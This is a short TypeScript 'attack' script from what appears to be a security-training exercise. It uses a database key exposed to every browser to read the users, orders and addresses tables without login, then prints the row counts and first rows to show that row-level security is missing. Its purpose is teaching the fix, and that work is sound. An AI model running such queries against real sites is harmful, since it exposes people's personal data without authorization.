// Day 5 · Break it: query the database with the public key, the way anyone visiting the site can.
// Usage: npm run attack:day05-public-key
import { start } from "./lib";
import { request } from "../checks/lib/http";

async function main() {
  start("Day 5 · The public data key");
  const key = process.env.NEXT_PUBLIC_DATA_KEY ?? "";
  console.log(`The key is in every visitor's browser (it starts with NEXT_PUBLIC_): ${key}\n`);
  for (const table of ["users", "orders", "addresses"]) {
    const reply = await request(`/api/data/${table}`, { headers: { apikey: key } });
    const rows = Array.isArray(reply.json) ? reply.json : [];
    console.log(`/api/data/${table} with no login → ${reply.status}, ${rows.length} rows`);
    if (rows[0]) console.log("   first row:", rows[0]);
  }
  console.log("\nThe key is meant to be public. Row-level security is what should stop this.");
  process.exit(0);
}

main();
